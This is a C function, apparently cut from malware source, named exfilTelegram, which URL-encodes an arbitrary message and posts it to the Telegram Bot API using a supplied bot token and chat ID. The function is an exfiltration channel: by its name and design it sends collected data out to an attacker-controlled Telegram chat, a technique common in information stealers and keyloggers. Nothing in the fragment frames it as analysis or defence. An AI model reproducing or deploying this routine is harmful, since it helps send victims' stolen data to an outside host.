void exfilTelegram(char *message, char *chatId, char *botToken){
    char *hostname = "api.telegram.org";
    char *portNumber = "443";
    char path[70] = {0};
    snprintf(path, sizeof(path), "%s/sendMessage", botToken);

    char *encoded = url_encode(message);
    char parameter[30000] = {0}; 
    snprintf(parameter, sizeof(parameter), "chat_id=%s&text=%s", chatId, encoded);

    POST_HTTPS(hostname, portNumber, path, parameter);
}